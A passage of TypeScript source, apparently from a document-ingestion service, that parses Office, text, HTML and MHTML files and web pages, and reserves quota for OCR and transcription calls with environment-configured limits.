    // The output is capped at the same character limit as the public write endpoint. Over it is a permanent failure
    // with no fallback: the fallback would extract just as much from the same package.
    assertWithinContentLimit(file, markdown, format)
    const title = officeCoreTitle(file.bytes) ?? firstOfficeHeading(markdown)
    return {
      content: markdown,
      format: "markdown",
      meta: { filename: file.filename, modality: "office", office_format: format, office_parser: "anydoc" },
      ...(title === undefined ? {} : { title }),
    }
  }
  let text: string
  try {
    text = extractOfficeText(format, file.bytes)
  } catch (error) {
    throw new PermanentProcessingError(
      `unsupported file type: ${file.filename} cannot be read as ${format}`
      + ` (it may be encrypted, a corrupt package or not OOXML at all; both anydoc and the fallback extraction failed): ${
        error instanceof Error ? error.message : "unknown"
      }`,
    )
  }
  const downgrade = `anydoc conversion failed (${anydocReason}); fell back to built-in plain-text extraction (no heading or table structure)`
  if (text.trim() === "") {
    return noRecallableDocument(file, "office", [
      `detected as ${format}`,
      downgrade,
      "the document has no extractable text (for example, it is all images or charts)",
    ])
  }
  assertWithinContentLimit(file, text, format)
  const title = officeCoreTitle(file.bytes)
  return {
    content: text,
    format: "text",
    meta: {
      filename: file.filename,
      modality: "office",
      office_format: format,
      office_parser: "builtin",
      downgrades: [downgrade],
    },
    ...(title === undefined ? {} : { title }),
  }
}

// `# Slide N` / `# Sheet <name>` are anchors synthesized during splitting, not headings the author wrote.
const SYNTHETIC_OFFICE_HEADING = /^(?:Slide \d+|Sheet .+)$/u

const OFFICE_HEADING_OPENING = /^#{1,6}[ \t]+/u

/**
 * Returns the heading text of a line, identical to `/^#{1,6}[ \t]+(.+?)[ \t#]*$/m`. In that regex the lazy `.+?`
 * followed by `[ \t#]*$` backtracks cubically on `# a` plus thousands of spaces plus more text, so this walks backwards
 * character by character.
 */
function officeHeadingText(line: string): string | undefined {
  const opening = OFFICE_HEADING_OPENING.exec(line)
  if (opening === null) return undefined
  const rest = line.slice(opening[0].length)
  let end = rest.length
  while (end > 0 && (rest[end - 1] === " " || rest[end - 1] === "\t" || rest[end - 1] === "#")) end -= 1
  // The lazy `.+?` consumes at least one character: a heading of only hash signs keeps the first.
  return end > 0 ? rest.slice(0, end) : rest.slice(0, 1)
}

/**
 * Returns the first heading the author wrote in the text, used as the title when the document properties have none.
 */
function firstOfficeHeading(markdown: string): string | undefined {
  for (const line of markdown.split(/\r\n|[\n\r\u2028\u2029]/u)) {
    const heading = officeHeadingText(line)?.trim()
    if (heading !== undefined && heading !== "" && !SYNTHETIC_OFFICE_HEADING.test(heading)) {
      return heading.length > 80 ? `${heading.slice(0, 80)}…` : heading
    }
  }
  return undefined
}

/**
 * Text files share the character limit of the public write endpoint (`CONTENT_MAX_CHARS`) after decoding. Over it is a
 * permanent `document_too_large`, rejected before anything is stored and before the synchronous HTML extraction can
 * block the event loop and the lease heartbeat.
 */
function assertWithinContentLimit(file: FilePayload, text: string, kind: string): void {
  if (text.length <= CONTENT_MAX_CHARS) return
  throw new PermanentProcessingError(
    `document_too_large: ${kind} ${file.filename} has ${text.length} characters after decoding, limit is ${CONTENT_MAX_CHARS}; split it into smaller documents`,
  )
}

/**
 * Full parse of a file in the text modality: decoding, encoding trace and the empty-input outcome. The sniffed encoding
 * is recorded in `documents.meta.downgrades`, and the return shape matches the other parsers.
 *
 * MHTML and SVG are also in the text modality, but they are markup, so their text is taken by structure
 * (`web-archive.ts`).
 */
export function parseTextFile(file: FilePayload): ParsedDocument {
  const table = delimitedFormat(file)
  if (table !== undefined) return parseTable(file, table)
  if (isXmind(file)) return parseXmind(file)
  const subtitle = subtitleFormat(file)
  if (subtitle !== undefined) return parseSubtitle(file, subtitle)
  if (isMhtmlFile(file)) return parseMhtmlFile(file)
  if (isSvgFile(file)) return parseSvgFile(file)
  const decoded = decodeTextBytes(file)
  assertWithinContentLimit(file, decoded.text, "text")
  // Normalize before taking the title: with CR-only line endings left as they are, the first line would be the whole
  // text.
  const content = normalizeDocumentText(decoded.text)
  if (content === "") {
    return noRecallableDocument(file, "text", [...decoded.notes, "content is empty (no text left after removing whitespace)"])
  }
  const title = firstLineTitle(content)
  return {
    content,
    format: "text",
    meta: {
      filename: file.filename,
      modality: "text",
      encoding: decoded.encoding,
      encoding_source: decoded.source,
      ...(decoded.notes.length === 0 ? {} : { downgrades: decoded.notes }),
    },
    ...(title === undefined ? {} : { title }),
  }
}

const HTML_MIME = new Set(["text/html", "application/xhtml+xml"])
const HTML_EXT = new Set([".html", ".htm", ".xhtml"])

/**
 * Reports an imported web page file ("Save as web page", note app exports). These stay in the text modality in
 * classifyFile.
 */
export function isHtmlFile(file: Pick<FilePayload, "filename" | "mime">): boolean {
  return HTML_MIME.has(normalizedMime(file.mime)) || HTML_EXT.has(extname(file.filename).toLowerCase())
}

// Break lines per block in the tag-stripping fallback: textContent would join `<p>a</p><p>b</p>` into "ab".
const BLOCK_SELECTOR = "p,div,br,li,tr,h1,h2,h3,h4,h5,h6,section,article,blockquote,pre,header,footer"

/**
 * Strips tags to plain text with line breaks between block elements. Also used as the fallback for HTML email bodies.
 *
 * When the markup is too complex for a DOM (too deep or too many elements, see `dom.ts`), a linear scan strips the tags
 * instead: less precise about blocks, but the text is still indexed rather than the whole file failing.
 */
export function htmlToPlainText(html: string): string {
  let text: string
  try {
    const { document } = parseHtml(html)
    for (const element of document.querySelectorAll("script,style,noscript,template,head")) element.remove()
    for (const element of document.querySelectorAll(BLOCK_SELECTOR)) element.appendChild(document.createTextNode("\n"))
    text = (document.body ?? document.documentElement)?.textContent ?? ""
  } catch (error) {
    if (!(error instanceof MarkupTooComplexError)) throw error
    text = markupToPlainText(html)
  }
  return normalizeDocumentText(text.replace(/(?<![ \t])[ \t]+\n/gu, "\n").replace(/\n{3,}/gu, "\n\n"))
}

const PLAIN_TEXT_DROPPED: PairedElementOptions = { names: ["script", "style", "noscript", "template", "head"], ignoreCase: true, opener: "tag", closerSpace: true }
/**
 * Opening or closing tags of the `BLOCK_SELECTOR` elements. Every match ends at `>`, and `replaceClosed` keeps it
 * linear.
 */
const PLAIN_TEXT_BREAK = /<\/?(?:p|div|br|li|tr|h[1-6]|section|article|blockquote|pre|header|footer)(?=[\s/>])[^>]*>/giu
const PLAIN_TEXT_ENTITIES: Readonly<Record<string, string>> = { nbsp: " ", lt: "<", gt: ">", quot: '"', apos: "'", amp: "&" }

/**
 * Strips tags without a DOM: drops invisible elements, turns block tags into line breaks, removes other tags and
 * decodes common entities. Linear.
 */
function markupToPlainText(html: string): string {
  const visible = replacePairedElements(html, PLAIN_TEXT_DROPPED, () => "")
  const text = replaceClosed(replaceClosed(visible, ">", PLAIN_TEXT_BREAK, "\n"), ">", /<[^>]*>/gu, "")
  return text.replace(/&(?:#(\d{1,7})|#[xX]([0-9a-fA-F]{1,6})|([a-z]{2,4}));/gu, (entity, decimal?: string, hex?: string, name?: string) => {
    if (name !== undefined) return PLAIN_TEXT_ENTITIES[name] ?? entity
    const code = decimal !== undefined ? Number.parseInt(decimal, 10) : Number.parseInt(hex ?? "", 16)
    return code > 0 && code <= 0x10ffff && (code < 0xd800 || code > 0xdfff) ? String.fromCodePoint(code) : entity
  })
}

// Per the HTML specification browsers look for `<meta charset>` only in the first 1024 bytes; the margin allows for a
// long <head>.
const META_CHARSET_SCAN_BYTES = 4096
const META_CHARSET = /<meta\b[^>]*?\bcharset\s*=\s*(?:["']\s*)?([A-Za-z0-9_.:-]+)/iu

/**
 * Applies the encoding the page declares (`<meta charset=gbk>` or a charset in `http-equiv`). A charset in the mime
 * wins, as an HTTP header wins over meta; sniffing runs only when neither exists.
 */
export function withDeclaredHtmlCharset(file: FilePayload): FilePayload {
  if (/;\s*charset\s*=/iu.test(file.mime)) return file
  const head = Buffer.from(file.bytes.subarray(0, META_CHARSET_SCAN_BYTES)).toString("latin1")
  const declared = META_CHARSET.exec(head)?.[1]?.toLowerCase()
  if (declared === undefined) return file
  const base = normalizedMime(file.mime) === "" ? "text/html" : normalizedMime(file.mime)
  return { ...file, mime: `${base}; charset=${declared}` }
}

type HtmlSource = {
  readonly html: string
  readonly decoded: Pick<DecodedText, "encoding" | "source" | "notes">
  readonly baseUrl: string
  /** Prefix of meta.extractor: `html` / `mhtml`. */
  readonly kind: string
}

function htmlDocument(file: FilePayload, source: HtmlSource): ParsedDocument {
  const { decoded } = source
  const article = extractArticle(source.html, source.baseUrl)
  const common = { filename: file.filename, modality: "text", encoding: decoded.encoding, encoding_source: decoded.source }
  if (article !== undefined) {
    return {
      content: article.markdown,
      format: "markdown",
      meta: { ...common, extractor: `${source.kind}-file`, ...(decoded.notes.length === 0 ? {} : { downgrades: decoded.notes }) },
      ...(article.title === undefined ? {} : { title: article.title }),
    }
  }
  const text = htmlToPlainText(source.html)
  const downgrades = [...decoded.notes, "no article body extracted from the HTML file (empty or below the quality gate); fell back to tag-stripped plain text"]
  if (text === "") return noRecallableDocument(file, "text", [...downgrades, "no text left after removing tags"])
  const title = firstLineTitle(text)
  return {
    content: text,
    format: "text",
    meta: { ...common, extractor: `${source.kind}-text`, downgrades },
    ...(title === undefined ? {} : { title }),
  }
}

function localBaseUrl(file: FilePayload, fallbackName: string): string {
  return `file:///${encodeURIComponent(file.filename.split("/").pop() ?? fallbackName)}`
}

/**
 * Parses an HTML file through web article extraction, so tags, scripts and styles do not land in the text.
 *
 * It uses the same extractor as web clipping (`extractArticle`) and produces Markdown, so headings and paragraphs feed
 * the heading locator. When no article can be extracted (a very short page, or one that fails the quality gate), it
 * falls back to tag-stripped plain text and records the downgrade reason.
 *
 * The base URL is `file:///<filename>`: a local file has no real source address, and resolving relative links against
 * file: at least does not impersonate a website.
 */
export function parseHtmlFile(file: FilePayload): ParsedDocument {
  const decoded = decodeTextBytes(withDeclaredHtmlCharset(file))
  // Reject over the character limit before extraction: extraction is synchronous and an oversized page would block the
  // event loop.
  assertWithinContentLimit(file, decoded.text, "html")
  return htmlDocument(file, { html: decoded.text, decoded, baseUrl: localBaseUrl(file, "document.html"), kind: "html" })
}

/** MHTML: the main page HTML is taken out and then follows the same extraction as an HTML file. */
function parseMhtmlFile(file: FilePayload): ParsedDocument {
  const main = mhtmlMainDocument(file)
  if (main === undefined) {
    return noRecallableDocument(file, "text", ["MHTML has no text/html part; no page to extract"])
  }
  assertWithinContentLimit(file, main.decoded.text, "mhtml")
  const baseUrl = main.location !== undefined && /^https?:\/\//iu.test(main.location)
    ? main.location
    : localBaseUrl(file, "document.mhtml")
  return htmlDocument(file, { html: main.decoded.text, decoded: main.decoded, baseUrl, kind: "mhtml" })
}

/**
 * A page stored by its visible text because no article was found in it (`extractPageText`): plain text, with the
 * reasons the article levels gave recorded as downgrades.
 */
function pageTextDocument(url: string, page: { readonly title?: string; readonly text: string }, extractor: string, downgrades: readonly string[]): ParsedDocument {
  return {
    content: page.text,
    format: "text",
    meta: { url, extractor, downgrades: [...downgrades, "stored the page's visible text instead of an extracted article"] },
    ...(page.title === undefined ? {} : { title: page.title }),
  }
}

function recordToText(fields: Record<string, string>): string {
  return Object.entries(fields)
    .map(([key, value]) => `${key}: ${value}`)
    .join("\n")
}

type EnvMap = Record<string, string | undefined>

/** Returns only the host name for error messages; an unparsable URL yields a placeholder, never the full string. */
function hostForMessage(url: string): string {
  try {
    return new URL(url).host || "unknown-host"
  } catch {
    return "unknown-host"
  }
}

export type ParserDeps = {
  /**
   * Fetches the full page HTML from the engine (reuses the snapshotter, inheriting its Referer and private-network
   * protection).
   */
  readonly fetchHtml?: (url: string, signal?: AbortSignal) => Promise<string>
  /**
   * External call ledger: each request reported by a recognition command is recorded here
   * (`recognition/usage-file.ts`).
   */
  readonly recorder?: ProviderCallRecorder
}

/**
 * Gives the recognition command a usage file and, after it ends (success, failure, timeout or cancellation alike),
 * records every request it reported in the ledger. Recording happens in the context of the parse job, so tenant and job
 * id are attached. Fallback event counts are collected even without a ledger recorder.
 *
 * Monthly model quota of the free plan: before the command starts, the whole `estimate` is reserved (OCR by page,
 * transcription by full duration). If it does not fit, `ModelQuotaExceededError` is thrown, the command does not start
 * and the provider is never called; the parse fails permanently with processing status `quota_exceeded`. The
 * reservation is released after usage is recorded.
 */
async function withRecognitionUsage(
  recorder: ProviderCallRecorder | undefined,
  admit: () => Promise<ProviderCallAdmission>,
  run: (usageEnv: Record<string, string>) => Promise<RecognitionResult>,
): Promise<RecognitionResult> {
  const admission = await admit()
  const dir = await mkdtemp(join(tmpdir(), 'mirabase-usage-'))
  const path = join(dir, 'calls.jsonl')
  // The command exited by itself (it has an exit code) rather than being stopped by timeout, cancellation or a signal.
  let exitedByItself = false
  try {
    const result = await run({ [PROVIDER_USAGE_FILE_ENV]: path })
    exitedByItself = typeof result.status === "number"
    return result
  } finally {
    // The reservation is settled against the reported lines; requests whose cost is unknown (cancelled command, async
    // transcription that stopped polling) are charged at the reservation (`unconfirmedUsage`).
    const recorded = await readRecognitionUsage(path)
    for (const call of recorded) safeRecord(recorder, call)
    // The command reports one line per request, so exiting by itself with no line means no request was sent (missing
    // key, missing ffmpeg, full disk, crash on reading the file) and nothing is charged against the reservation. A
    // command that was stopped with no lines remains unknown.
    admission.release(recorded.length === 0 && exitedByItself ? [CALL_NOT_SENT] : recorded)
    for (const event of await readRecognitionFallbackEvents(path)) recordAsrFallback(event.reason_code, event)
    await rm(dir, { recursive: true, force: true }).catch(() => {})
  }
}

/** Tokens reserved per OCR page (image input plus text output); settled at actual usage after recording. */
const OCR_RESERVATION_TOKENS_PER_PAGE = { input: 2_000, output: 1_500 } as const
/**
 * When the duration cannot be measured (no ffprobe, unreadable container), it is derived from the byte count at 16
 * kbit/s: lower than common speech bitrates, so the estimate only errs long.
 */
const ASR_FLOOR_BYTES_PER_SECOND = 2_000
const ASR_RESERVATION_TTL_SECONDS = 6 * 3600 + 900

function ocrEstimate(pages: number): ProviderCallEstimate {
  return {
    stage: "ocr", provider: "dashscope", model: DEFAULT_OCR_MODEL,
    inputTokens: pages * OCR_RESERVATION_TOKENS_PER_PAGE.input, outputTokens: pages * OCR_RESERVATION_TOKENS_PER_PAGE.output,
    // A slice of several pages is several requests: a request with unknown cost is charged at most one page
    // (`unconfirmedUsage`).
    perRequest: { inputTokens: OCR_RESERVATION_TOKENS_PER_PAGE.input, outputTokens: OCR_RESERVATION_TOKENS_PER_PAGE.output },
  }
}

/**
 * Measures the duration and reserves the full amount before transcription. Only metered tenants reach this (the
 * reservation is lazy): the original is written to a temporary file for ffprobe and deleted afterwards. Long recordings
 * use file transcription (`DEFAULT_FILETRANS_MODEL`) and short ones the short-audio interface at the same price, so one
 * price is reserved.
 */
async function admitTranscription(recorder: ProviderCallRecorder | undefined, file: FilePayload): Promise<ProviderCallAdmission> {
  if (recorder?.admit === undefined) return NOOP_PROVIDER_CALL_ADMISSION
  // The reservation outlives the transcription timeout cap (`scaledAudioTimeoutMs`, at most 6 hours) by a quarter of an
  // hour. If the process crashes, the reservation only expires then, which can overcount but never undercount.
  return admitProviderCall(recorder, () => transcriptionEstimate(file), { ttlSeconds: ASR_RESERVATION_TTL_SECONDS })
}

/**
 * Estimates the transcription usage of a recording: the larger of the duration declared in the container and the
 * measured one, or derived from the byte count when neither is available (which only errs long, see
 * `transcriptionReservationSeconds`). Shared by the built-in transcription and transcription plugins.
 */
async function transcriptionEstimate(file: FilePayload, options: { readonly measure: boolean } = { measure: true }): Promise<ProviderCallEstimate> {
  let declaredMs: number | undefined
  let measuredMs: number | undefined
  const dir = await mkdtemp(join(tmpdir(), 'mirabase-asr-probe-'))
  try {
    const path = join(dir, audioTempFilename(file))
    await writeFile(path, file.bytes)
    // `measure: false` reads only the declared duration without reading the whole audio track. It is used only for
    // ledger lines of unmetered tenants, which constrain no quota. Reservations for metered tenants still take the
    // larger of the two.
    ;[declaredMs, measuredMs] = await Promise.all([probeMediaDurationMs(path), options.measure ? measureMediaDurationMs(path) : undefined])
  } finally {
    await rm(dir, { recursive: true, force: true }).catch(() => {})
  }
  const seconds = transcriptionReservationSeconds({ declaredMs, measuredMs, bytes: file.bytes.byteLength })
  return { stage: "asr", provider: "dashscope", model: DEFAULT_FILETRANS_MODEL, units: seconds, unit: "seconds" }
}

// Scanned PDFs are split into OCR calls by page. One host command is limited to OCR_TIMEOUT_MS, which at about 12 s per
// page cannot cover more than 8 pages. Pages per slice and total pages are both configurable; the total limit keeps a
// huge scan from becoming hundreds of host commands in one job.
const DEFAULT_OCR_PAGES_PER_SLICE = 8
const DEFAULT_OCR_MAX_TOTAL_PAGES = 200

function resolvePositiveIntEnv(env: EnvMap, key: string, fallback: number): number {
  const raw = env[key]?.trim()
  if (raw === undefined || raw === "") return fallback
  const parsed = Number(raw)
  return Number.isInteger(parsed) && parsed > 0 ? parsed : fallback
}

/**
 * Selects the recognition implementation (`MIRABASE_OCR`, `MIRABASE_ASR`): unset or `command` uses the command-line
 * contract (`MIRABASE_OCR_CMD`, `MIRABASE_WHISPER_CMD`), `none` disables recognition even if a command is configured,
 * and any other name is looked up in the plugin registry, failing at startup when missing. Plugins take recognition
 * slots like commands (`MIRABASE_RECOGNITION_CONCURRENCY`) and their output passes the same validation.
 */
function selectRecognition<T>(
  env: EnvMap, variable: "MIRABASE_OCR" | "MIRABASE_ASR", registry: ProviderRegistry<T>, recorder: ProviderCallRecorder | undefined,
): "command" | "none" | { readonly id: string; readonly plugin: T } {
  const mode = env[variable]?.trim().toLowerCase() ?? ""
  if (mode === "" || mode === "command") return "command"
  if (mode === "none") return "none"
  const plugin = registry.create(mode, { env, ...(recorder === undefined ? {} : { recorder }) })
  if (plugin === undefined) throw new Error(unknownProviderMessage(variable, mode, registry.port, registry))
  return { id: mode, plugin }
}

export function createParserAdaptersFromEnv(env: EnvMap = process.env, deps: ParserDeps = {}): ParserAdapters {
  const ocrChoice = selectRecognition(env, "MIRABASE_OCR", providerRegistries.ocr, deps.recorder)
  const asrChoice = selectRecognition(env, "MIRABASE_ASR", providerRegistries.asr, deps.recorder)
  const whisperCmd = asrChoice === "command" ? env["MIRABASE_WHISPER_CMD"]?.trim() : undefined
  const ocrCmd = ocrChoice === "command" ? env["MIRABASE_OCR_CMD"]?.trim() : undefined
  const ocrPagesPerSlice = resolvePositiveIntEnv(env, "MIRABASE_OCR_PAGES_PER_SLICE", DEFAULT_OCR_PAGES_PER_SLICE)
  const ocrMaxTotalPages = resolvePositiveIntEnv(env, "MIRABASE_OCR_MAX_TOTAL_PAGES", DEFAULT_OCR_MAX_TOTAL_PAGES)
  const recognitionConcurrency = resolvePositiveIntEnv(env, "MIRABASE_RECOGNITION_CONCURRENCY", DEFAULT_RECOGNITION_CONCURRENCY)
  // OCR and transcription have separate budgets: their provider concurrency limits differ, and a long recording must
  // not take image slots. Both default to `MIRABASE_RECOGNITION_CONCURRENCY`. The limits are per process.
  const ocrConcurrency = resolvePositiveIntEnv(env, "MIRABASE_OCR_CONCURRENCY", recognitionConcurrency)
  const asrConcurrency = resolvePositiveIntEnv(env, "MIRABASE_ASR_CONCURRENCY", recognitionConcurrency)
  const limitOcr = createRecognitionLimiter(ocrConcurrency, {
    maxWaitMs: OCR_QUEUE_MAX_WAIT_MS,
    waitExceeded: (waited) => new ProviderRateLimitError(`ocr recognition capacity busy: waited ${waited}ms for a slot`, undefined),
  })
  const limitAsr = createRecognitionLimiter(asrConcurrency, {
    maxWaitMs: ASR_QUEUE_MAX_WAIT_MS,
    waitExceeded: (waited) => new ProviderRateLimitError(`asr recognition capacity busy: waited ${waited}ms for a slot`, undefined),
  })

  const media = createMediaParsers({
    ...(ocrCmd ? { ocr: { recognize: (file: FilePayload, slice?: PdfOcrSlice) => {
      // When this job is cancelled, queued callers leave the queue and the running command group is stopped.
      const signal = currentJobSignal()
      const pages = slice === undefined ? 1 : Math.max(1, slice.to - slice.from + 1)
      return limitOcr(() => withRecognitionUsage(deps.recorder, () => admitProviderCall(deps.recorder, () => ocrEstimate(pages)), (usageEnv) => runHostCommand(ocrCmd, file, {
        tempFilename: slice === undefined ? imageTempFilename(file) : 'input.pdf', tempPrefix: 'mirabase-ocr-', timeoutMs: OCR_TIMEOUT_MS,
        env: { ...STRUCTURED_OUTPUT_ENV, ...usageEnv, ...(slice === undefined ? {} : { OCR_PAGE_FROM: String(slice.from), OCR_PAGE_TO: String(slice.to) }) },
        ...(signal === undefined ? {} : { signal }),
      })), signal).then((result) => throwIfRecognitionFailed(result, "ocr"))
    } } } : {}),
    ...(whisperCmd ? { asr: { transcribe: (file: FilePayload) => {
      const signal = currentJobSignal()
      return limitAsr(() => withRecognitionUsage(deps.recorder, () => admitTranscription(deps.recorder, file), (usageEnv) => runHostCommand(whisperCmd, file, {
        tempFilename: audioTempFilename(file), tempPrefix: 'mirabase-audio-', timeoutMs: AUDIO_TIMEOUT_MS, env: { ...STRUCTURED_OUTPUT_ENV, ...usageEnv, [ASR_HINTS_ENV]: file.asr_hints === undefined ? '' : JSON.stringify(AsrHintsSchema.parse(file.asr_hints)) },
        resolveTimeoutMs: async (inputPath) => scaledAudioTimeoutMs(await probeMediaDurationMs(inputPath)),
        ...(signal === undefined ? {} : { signal }),
      })), signal).then((result) => throwIfRecognitionFailed(result, "asr"))
    } } } : {}),
    // Plugins reserve the free plan's model quota like commands (OCR by page, transcription by full duration); when a
    // plugin records no usage itself, one line is recorded from the estimate.
    ...(typeof ocrChoice === "object" ? { ocr: { recognize: (file: FilePayload, slice?: PdfOcrSlice) => {
      const signal = currentJobSignal()
      const pages = slice === undefined ? 1 : Math.max(1, slice.to - slice.from + 1)
      return limitOcr(() => meterPluginCall(deps.recorder, () => ({ ...ocrEstimate(pages), provider: "other", model: pluginModel(ocrChoice.id) }),
        () => ocrChoice.plugin.recognize(file, slice)), signal).then((result) => throwIfRecognitionFailed(result, "ocr"))
    } } } : {}),
    ...(typeof asrChoice === "object" ? { asr: { transcribe: (file: FilePayload) => {
      const signal = currentJobSignal()
      return limitAsr(() => meterPluginCall(deps.recorder, async () => ({ ...await transcriptionEstimate(file), provider: "other", model: pluginModel(asrChoice.id) }),
        () => asrChoice.plugin.transcribe(file), {
          ttlSeconds: ASR_RESERVATION_TTL_SECONDS,
          ledgerEstimate: async () => ({ ...await transcriptionEstimate(file, { measure: false }), provider: "other", model: pluginModel(asrChoice.id) }),
        }), signal).then((result) => throwIfRecognitionFailed(result, "asr"))
    } } } : {}),
    // No local vision model is wired in; the neutral port of the processing package stays, with its unconfigured, NRC
    // and failure behavior.
    vision: {
      model: "unconfigured",
      configured: false,
      async describe() { throw new ParsingNotConfiguredError("ocr") },
    },
    pdf: isolatedPdfTextExtractor(), validators: { ocr: OcrCapabilityResultSchema, asr: RawAsrSchema },
    isVideo: (file) => detectVideoContainer(file) !== undefined,
    // Cache key for successfully recognized slices of a scanned PDF, so a job retry neither reruns nor is charged for
    // them.
    contentKey: (bytes) => createHash("sha256").update(bytes).digest("hex"),
  }, { ocrPagesPerSlice, ocrMaxTotalPages })

  return {
    parseText(text) {
      const content = text.trim()
      // Empty input (a 0-byte file, a whitespace-only paste) stays empty on rerun: it is "no retrievable content", like
      // an image without text, not a failure.
      if (content === "") {
        const reason = "content is empty (no text left after removing whitespace)"
        const empty: ParsedDocument = {
          content: "",
          format: "text",
          meta: { modality: "text", outcome: "no_recallable_content", downgrades: [reason] },
          noRecallableContent: reason,
        }
        return Promise.resolve(empty)
      }
      const title = firstLineTitle(content)
      const parsed: ParsedDocument = {
        content,
        format: "text",
        ...(title === undefined ? {} : { title }),
      }
      return Promise.resolve(parsed)
    },

    // Two levels:
    // 1. The rendered DOM that comes with a clip -> local extraction (best fidelity for logged-in pages and SPAs).
    // 2. HTML fetched by the engine -> local extraction (server-rendered pages; SSRF protection is in the snapshotter).
    // When both fail, a retryable error carries the real reason of each level. No external scraping provider is used.
    async parseUrl(url, html) {
      // Keep the real reason of every level: reporting only the last one misleads debugging, since the cause is often a
      // 403 or a failed quality gate at the previous level.
      const downgrades: string[] = []
      if (html !== undefined) {
        const fromDom = await isolatedArticle(html, url)
        if (fromDom !== undefined) {
          return {
            content: fromDom.markdown,
            format: "markdown",
            meta: {
              url,
              extractor: "local-dom",
              ...(fromDom.coverUrl === undefined ? {} : { coverUrl: fromDom.coverUrl }),
              // Block anchors are given only at this level. The snapshot stage uses the same `payload.html` (see
              // ingest/stage-snapshot.ts), so selector and snapshot_hash refer to the same bytes. A fetch by the engine
              // may return a different DOM, where anchors would be a guess.
              ...(fromDom.blocks === undefined
                ? {}
                : {
                    dom_anchor: {
                      snapshot_hash: hashBytes(html),
                      // Stored keys are snake_case like the rest of meta; start/end are a UTF-8 byte range in the text,
                      // in the same coordinates as chunks.char_start.
                      blocks: fromDom.blocks.map((block) => ({
                        selector: block.selector,
                        start: block.start,
                        end: block.end,
                        text_bytes: block.textBytes,
                      })),
                    },
                  }),
            },
            ...(fromDom.title === undefined ? {} : { title: fromDom.title }),
          }
        }
        downgrades.push(`${URL_NO_ARTICLE_REASON} from the clipped DOM (empty or below the quality gate)`)
      }
      if (deps.fetchHtml !== undefined) {
        try {
          // An in-flight fetch is aborted when its job is cancelled, deleted or loses its lease.
          const fetched = await deps.fetchHtml(url, currentJobSignal())
          const fromFetch = await isolatedArticle(fetched, url)
          if (fromFetch !== undefined) {
            return {
              content: fromFetch.markdown,
              format: "markdown",
              meta: {
                url,
                extractor: "local-fetch",
                ...(fromFetch.coverUrl === undefined ? {} : { coverUrl: fromFetch.coverUrl }),
              },
              ...(fromFetch.title === undefined ? {} : { title: fromFetch.title }),
            }
          }
          downgrades.push(`${URL_NO_ARTICLE_REASON} from the HTML fetched by the engine (empty or below the quality gate)`)
          const fetchedText = await isolatedPageText(fetched, url)
          if (fetchedText !== undefined) return pageTextDocument(url, fetchedText, "local-fetch-text", downgrades)
        } catch (error) {
          // A fetch failure (anti-bot, timeout, private-network block) is recorded as a reason and then thrown,
          // together with the DOM level's, as a retryable outcome.
          downgrades.push(`${URL_FETCH_FAILED_REASON}: ${error instanceof Error ? error.message : String(error)}`)
        }
      } else {
        downgrades.push("engine fetch is not enabled (no fetchHtml injected)")
      }
      // Last level: the visible text of the clipped DOM, when the page could not be fetched again.
      if (html !== undefined) {
        const clippedText = await isolatedPageText(html, url)
        if (clippedText !== undefined) return pageTextDocument(url, clippedText, "local-dom-text", downgrades)
      }
      // Host name only: this message goes into logs with job.failed, and private paths, signatures and share tokens in
      // the full URL must not. Clients still recognize the prefix "url parsing failed" as a page that could not be
      // opened.
      throw new Error(urlFailureMessage(hostForMessage(url), downgrades))
    },

    async parseImage(file) {
      try { return await media.parseImage(file) }
      catch (error) {
        if (error instanceof ParsingNotConfiguredError) throw new JobNotConfiguredError(error.slot)
        throw error
      }
    },
    parsePdf: media.parsePdf,
    async parseAudio(file) {
      try { return await media.parseAudio(file) }
      catch (error) {
        if (error instanceof ParsingNotConfiguredError) throw new JobNotConfiguredError(error.slot)
        throw error
      }
    },

    parseRecord(fields) {
      return Promise.resolve({
        content: recordToText(fields),
        format: "text" as const,
        meta: { modality: "record" },
      })
    },

    parseEvent(name, payload) {
      return Promise.resolve({
        title: name,
        content: `${name}\n${recordToText(payload)}`,
        format: "text" as const,
        meta: { modality: "event" },
      })
    },
  }
}
